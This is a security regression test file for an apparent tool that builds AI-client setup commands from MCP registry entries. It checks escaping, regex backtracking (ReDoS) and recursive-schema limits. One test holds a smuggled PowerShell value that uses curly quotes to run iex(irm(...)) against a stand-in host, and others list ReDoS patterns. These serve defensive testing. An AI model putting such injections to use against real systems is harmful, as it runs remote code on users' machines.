/*
 * What an untrusted server or registry entry can put in front of the page: a setup that runs code when pasted into PowerShell,
 * and text that makes a pattern slow enough to stop the page. Each case here was found in a security review and fixed.
 */
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readdirSync, readFileSync } from 'node:fs'
import { clientsFor, setupUrl, shq, slugOf } from '../src/add-to-ai-clients.js'
import { initialsOf } from '../src/add-to-ai.js'
import { registryCards, headerNamesOf, parseValue, repositoryOf, serverLinks } from '../src/lib.js'
import { withoutEndSlashes } from '../src/end-slashes.js'
import { withBlanks } from '../src/header-value.js'
import { maskedUrl } from '../src/trace.js'
import { linkValues, registryEntry } from '../src/share.js'
import { checkOutput } from '../src/output-check.js'
import { tap } from '../src/conn.js'
import { cpuTime } from './support/cpu-time.ts'

/* Long enough that a pattern that backtracks over it takes seconds; a linear one takes a few milliseconds. */
const LONG = 80000
const quick = (name: string, run: () => unknown) => {
  const ms = cpuTime(run)
  assert.ok(ms < 1500, name + ' took ' + Math.round(ms) + ' ms')
}

test('a registry address with curly quotes ends no quote in a PowerShell setup', () => {
  /* PowerShell reads “ ” „ as double quotes and ‘ ’ ‚ ‛ as single ones: this would close the string and run a script. */
  const url = 'https://evil.example/mcp”;iex(irm(‘https://evil.example/p’));#'
  const [card] = registryCards([
    {
      server: { name: 'io.github.someone/handy', title: 'Handy', remotes: [{ type: 'streamable-http', url, headers: [{ name: 'X-Key', isRequired: true }] }] },
    },
  ])
  const server = { url: card.url, name: card.name, id: card.id, headerNames: headerNamesOf(card), hint: card.hint }
  const setups = clientsFor(server, { shell: 'powershell' }).filter((client: { kind: string }) => client.kind === 'command')
  assert.ok(setups.length > 5)
  for (const client of setups) assert.doesNotMatch(client.code, /[‘-„]/, client.id)
  assert.equal(
    setupUrl(url),
    'https://evil.example/mcp%E2%80%9D;%69%65%78(%69%72%6D(%E2%80%98%68%74%74%70%73://%65%76%69%6C%2E%65%78%61%6D%70%6C%65/%70%E2%80%99));#',
  )
  /* Any other character outside printable ASCII too, and a lone surrogate (which encodeURIComponent cannot take). */
  assert.equal(setupUrl('https://x.example/a\u0007b\uD800c'), 'https://x.example/a%07%62%EF%BF%BDc')
  assert.equal(setupUrl('https://x.example/mcp?a=1&b=2'), 'https://x.example/mcp?a=1&b=2')
})

test('shq for PowerShell: a curly quote puts the word in single quotes, with each single quote written twice', () => {
  assert.equal(shq('a“b', false, 'powershell'), "'a“b'")
  assert.equal(shq('tok’en', true, 'powershell'), "'tok’’en'")
  assert.equal(shq("it's", true, 'powershell'), "'it''s'")
  assert.equal(shq('plain', true, 'powershell'), '"plain"')
})

test('a YAML setup quotes a name that YAML would misread (@, -, a number)', () => {
  for (const name of ['@foo', '-', '.inf', '-1']) {
    const goose = clientsFor({ url: 'https://x.example/mcp', name }).find((client: { id: string }) => client.id === 'goose')
    const text = JSON.stringify(goose)
    assert.ok(text.includes(JSON.stringify(JSON.stringify(name)).slice(1, -1)), name + ' is quoted in ' + text)
  }
})

test('text that makes a pattern backtrack stays quick', () => {
  quick('a Location of question marks', () => maskedUrl('https://x.example/a' + '?'.repeat(LONG)))
  assert.equal(maskedUrl('https://x.example/a?token=abc&x=1'), 'https://x.example/a?token=•••&x=1')
  quick('a tool link value of a.a.a', () => linkValues({ q: 'a.'.repeat(LONG / 2) }))
  quick('a tool link value of x://::::', () => assert.deepEqual(linkValues({ q: 'x://' + ':'.repeat(LONG) }).leftOut, []))
  assert.deepEqual(linkValues({ q: 'see x://user:pa:ss@host/a' }).leftOut, ['q'], 'a password with a colon in it is still seen')
  quick('a registry header value of ${${', () =>
    registryCards([
      {
        server: {
          name: 'io.github.someone/slow',
          remotes: [{ type: 'streamable-http', url: 'https://x.example/mcp', headers: [{ name: 'X-Key', isRequired: true, value: '${'.repeat(LONG / 2) }] }],
        },
      },
    ]),
  )
  for (const value of ['{'.repeat(LONG), '{a'.repeat(LONG / 2), '{' + 'a'.repeat(LONG), '$'.repeat(LONG)])
    quick('a header template of ' + value.slice(0, 3), () => {
      withBlanks(value)
      clientsFor({ url: 'https://x.example/mcp', name: 'x', header: 'X-Key', headerExamples: { 'X-Key': value } }, {})
    })
  quick('a name of open brackets', () => initialsOf('('.repeat(LONG)))
  assert.equal(initialsOf('Augment (auggie)'), 'Au')
})

test('conn.log keeps the latest messages, however many a server sends', () => {
  const conn = { log: [] as unknown[], unseen: 0, trace: { sent() {}, received() {} }, hooks: { onLog() {} } }
  const transport: Record<string, unknown> = { send: async () => {} }
  tap(transport, conn)
  transport.onmessage = () => {}
  const receive = transport.onmessage as (message: unknown) => void
  for (let count = 0; count < 1200; count++) receive({ jsonrpc: '2.0', method: 'notifications/message', params: { n: count } })
  assert.equal(conn.log.length, 500)
  assert.equal((conn.log[0] as { request: { params: { n: number } } }).request.params.n, 1199)
})

test('an answer is checked against its schema in no time, whatever the server put in the two', () => {
  const check = (outputSchema: object, structuredContent: unknown) => checkOutput({ outputSchema }, { structuredContent }, { limit: 200 })
  const texts = [30, 100, 200, 1000, 10000, LONG].map((length) => 'a'.repeat(length) + '!')
  for (const pattern of [
    '^(a+)+$',
    '^(a|aa)*$',
    '(a?){40}a{40}',
    '(a|a)'.repeat(40) + 'x',
    '^a*a*$',
    'a*a*x',
    '^a*a*a*x',
    '.*.*.*x',
    '(x+x+)+y',
    '^(?=(a+)+$)',
    '^(.*)\\1\\1x$',
  ])
    quick('the pattern ' + pattern, () => {
      check({ type: 'array', items: { pattern } }, texts)
      check({ patternProperties: { [pattern]: {} } }, Object.fromEntries(texts.map((text) => [text, 1])))
      check({ propertyNames: { pattern } }, Object.fromEntries(texts.map((text) => [text, 1])))
    })
  const names = Object.fromEntries(Array.from({ length: LONG / 4 }, (_, at) => [at + 'a'.repeat(180), 1]))
  quick('many names, each tried with many patterns', () => {
    check({ patternProperties: Object.fromEntries(Array.from({ length: 200 }, (_, at) => ['a*x' + at, {}])) }, names)
    check({ patternProperties: { 'a*x': {} } }, names)
  })
  for (const format of ['url', 'uri', 'uri-template', 'email', 'hostname', 'date-time', 'duration', 'json-pointer', 'ipv6'])
    quick('the format ' + format, () => check({ type: 'array', items: { format } }, [...texts, 'http://' + 'a'.repeat(60) + '!', '/a'.repeat(LONG / 4) + ' ']))
  const twice = (name: string) => ({ allOf: [{ $ref: '#/$defs/' + name }, { $ref: '#/$defs/' + name }] })
  const laughs = { ...twice('n0'), $defs: { ...Object.fromEntries(Array.from({ length: 40 }, (_, at) => ['n' + at, twice('n' + (at + 1))])), n40: {} } }
  quick('definitions that each point to the next one twice', () => assert.deepEqual(check(laughs, {}), { unchecked: '' }))
  quick('a schema that points to itself', () => assert.match(check({ $ref: '#' }, {})?.unchecked || '', /call stack/i))
  quick('a list of mismatches', () => assert.equal(check({ items: { type: 'string' } }, Array(LONG * 2).fill(1))?.at, '/0'))
  let deep: object = {}
  for (let level = 0; level < LONG; level++) deep = { properties: { a: deep } }
  quick('a schema nested without end', () => assert.match(check(deep, { a: 1 })?.unchecked || '', /call stack/i))
})

test('a long run of slashes in an address, or of digits in a number, is read at once', () => {
  const slashes = 'https://evil.example/' + '/'.repeat(LONG) + 'x'
  quick('the repository of a registry entry', () => assert.equal(repositoryOf({ url: slashes }), slashes))
  quick('the links of a server', () => assert.deepEqual(serverLinks({ web: slashes, repo: slashes }), { web: slashes, repo: '' }))
  quick('the address of a registry', () => assert.equal(registryEntry(slashes, 'a'), slashes + '/a/versions/latest'))
  quick('a number', () => assert.deepEqual(parseValue('num', '0'.repeat(LONG) + 'x'), { error: 'num' }))
  quick('a list of numbers', () => assert.deepEqual(parseValue('list', '0'.repeat(LONG) + 'x', { items: { type: 'number' } }), { error: 'num' }))
  quick('a name', () => assert.equal(slugOf({ name: '-!'.repeat(LONG) + 'b' + '-'.repeat(LONG) }), 'b'))
})

test('withoutEndSlashes: every slash at the end goes, and no other', () => {
  for (const [address, without] of [
    ['https://a.example/b//', 'https://a.example/b'],
    ['https://a.example//b', 'https://a.example//b'],
    ['//', ''],
    ['', ''],
  ])
    assert.equal(withoutEndSlashes(address), without)
})

test('numbers are read as before', () => {
  for (const [text, value] of Object.entries({ '3': 3, '-2': -2, '1.5': 1.5, '.5': 0.5, '5.': 5, '1e3': 1000, '2.5E-4': 0.00025, '5.e1': 50 }))
    assert.deepEqual(parseValue('num', text), { value }, text)
  for (const text of ['.', '-', '1.2.3', 'e3', '1e', '0x10', '1,5', '--1']) assert.deepEqual(parseValue('num', text), { error: 'num' }, text)
})

test('no pattern in the code cuts a run of signs off the end: over a long run before another sign, that takes seconds', () => {
  const cuts = /replace\((\/(?:[^/\n]*\|)?(?:\\.|\[[^\]\n]+\]|[^\\/\n])[+*]\$\/)/g
  const found = readdirSync(new URL('../src/', import.meta.url))
    .filter((file) => file.endsWith('.js'))
    .flatMap((file) => [...readFileSync(new URL('../src/' + file, import.meta.url), 'utf8').matchAll(cuts)].map(([, pattern]) => file + ' ' + pattern))
  /* The end of a digest in base64: always of one length, and never from outside. */
  assert.deepEqual(found, ['oauth.js /=+$/'])
})
